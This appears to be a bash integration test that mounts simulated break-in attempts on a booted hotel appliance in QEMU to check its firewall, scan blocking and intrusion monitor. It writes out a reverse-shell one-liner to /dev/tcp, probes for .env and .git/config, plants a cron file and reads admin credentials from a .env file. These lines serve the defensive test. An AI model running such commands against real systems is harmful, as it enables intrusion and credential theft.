#!/bin/bash
# Called by qemu-test.sh when GUEST_TAP is set. Arguments: the ssh options for the appliance.
# Break-in attempts against the booted appliance. This container is a device on its guest port.
SSH=(ssh "$@" root@localhost); GW=10.10.20.1; bad=0
say() { if [ "$2" = 1 ]; then echo "PASS: $1"; else echo "FAIL: $1 [$3]"; bad=1; fi; }
ip link set "$GUEST_TAP" up; for a in 37 66; do ip addr add 10.10.20.$a/24 dev "$GUEST_TAP"; done; sleep 2
get() { curl -s -m 25 -o /dev/null -w '%{http_code}' --interface "10.10.20.$1" "${@:3}" "http://$GW:$2" 2>/dev/null; true; }
r=$(get 37 5173/); say "guest device opens the hotel page" $([ "$r" = 200 ] && echo 1 || echo 0) "$r"
r=$(get 37 4000/health); say "guest device reaches the hotel API" $([ "$r" = 200 ] && echo 1 || echo 0) "$r"
r=$(get 37 4000/api/auth/login -H 'content-type: application/json' -d '{"username":"admin","password":"guess"}'); say "guest device can't try staff sign-in" $([ "$r" = 403 ] && echo 1 || echo 0) "$r"
r=$(curl -s -m 6 -o /dev/null -w '%{http_code}' --interface 10.10.20.37 http://$GW:3000/ 2>/dev/null); say "guest device can't open the staff console" $([ "$r" = 000 ] && echo 1 || echo 0) "$r"
nc -w 6 -s 10.10.20.37 $GW 22 </dev/null 2>/dev/null | grep -q SSH && o=0 || o=1; say "guest device can't reach SSH" $o open
for p in .env .git/config wp-login.php; do get 66 4000/$p >/dev/null; done
r=$(get 66 4000/health); say "scanning device is blocked" $([ "$r" = 403 ] && echo 1 || echo 0) "$r"
r=$(get 37 4000/health); say "the other guest device still works" $([ "$r" = 200 ] && echo 1 || echo 0) "$r"

cat > /tmp/panel.py <<'P'
import json, sys, urllib.request
env = dict(l.rstrip("\n").split("=", 1) for l in open("/opt/casting-platform/.env") if "=" in l and l[0] != "#")
def call(path, body=None, token=None):
    h = {"content-type": "application/json", **({"authorization": "Bearer " + token} if token else {})}
    return json.load(urllib.request.urlopen(urllib.request.Request("http://127.0.0.1:3000/casting-api" + path, json.dumps(body).encode() if body else None, h), timeout=60))
t = call("/api/auth/login", {"username": env["ADMIN_USERNAME"], "password": env["ADMIN_PASSWORD"]})["token"]
p = call("/api/ops/protection", token=t)
print(json.dumps({"blocked": [b["address"] + " " + b["reason"] for b in p["blocked"]], "sample": p["sample"], "weakKey": p["weakKey"], "consoleOnly": p["consoleOnly"]}))
P
scp -q "${@/-p/-P}" /tmp/panel.py root@localhost:/root/panel.py
p=$("${SSH[@]}" python3 /root/panel.py 2>&1 | tail -1); echo "panel: $p"
say "staff sign in through the console and see the blocked device" $(grep -q '10.10.20.66 trap' <<<"$p" && grep -q '"consoleOnly": true' <<<"$p" && grep -q '"weakKey": false' <<<"$p" && echo 1 || echo 0) see-panel

signs() { "${SSH[@]}" "python3 -c 'import json; s=json.load(open(\"/var/lib/casting-monitor/status.json\"))[\"security\"]; print(s[\"changed\"], s[\"suspicious\"])'" 2>/dev/null; }
until_signs() { for _ in $(seq 1 30); do s=$(signs); [ "$s" = "$1" ] && { echo 1; return; }; sleep 5; done; echo 0; }
"${SSH[@]}" 'python3 /usr/local/sbin/casting-monitor accept'
# The monitor reports changed files as unknown for its first five minutes. A fast machine gets here sooner.
"${SSH[@]}" 'while [ "$(cut -d. -f1 /proc/uptime)" -lt 300 ]; do sleep 5; done'
say "clean system shows no signs" $(until_signs "0 0") "$(signs)"
"${SSH[@]}" 'echo "# test" > /etc/cron.d/zz-breakin'
say "planted scheduled job is reported" $(until_signs "1 0") "$(signs)"
(sleep 400 | nc -l -p 9999 >/dev/null 2>&1) & sleep 1
"${SSH[@]}" "nohup setsid bash -c 'exec bash -i >/dev/tcp/10.0.2.2/9999 2>&1 0>&1' >/dev/null 2>&1 & echo started"
say "remote command shell is reported" $(until_signs "1 1") "$(signs)"
"${SSH[@]}" "journalctl -u casting-monitor --no-pager -o cat | grep security:"
"${SSH[@]}" 'rm /etc/cron.d/zz-breakin; pkill -f "^bash -i" ; rm -f /root/panel.py'; pkill -f 'nc -l' || true
say "signs clear after cleanup" $(until_signs "0 0") "$(signs)"
[ $bad = 0 ] && echo "ATTACK CHECKS PASSED" || echo "ATTACK CHECKS FAILED"; exit $bad
